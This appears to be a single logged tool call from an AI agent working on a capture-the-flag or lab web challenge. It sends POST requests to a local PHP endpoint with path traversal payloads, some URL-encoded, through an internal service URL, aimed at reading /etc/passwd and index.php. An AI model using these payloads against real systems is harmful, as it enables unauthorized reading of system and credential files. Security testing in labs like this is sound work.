# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://skumodel:4455/sku_read{{params(p)}}"},"fuzztag":true,"identifier":"","max-body-size":0,"max-requests":6,"method":"POST","regexp-match":"Phar file not found|flag\\{","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"p":["/../../etc/passwd","/../index.php","/..%2f..%2fetc%2fpasswd","/../sku_transfer","/../../../../etc/passwd","/%2e%2e/%2e%2e/etc/passwd"]}},"identifier":"test_sku_read_path_traversal"}
```

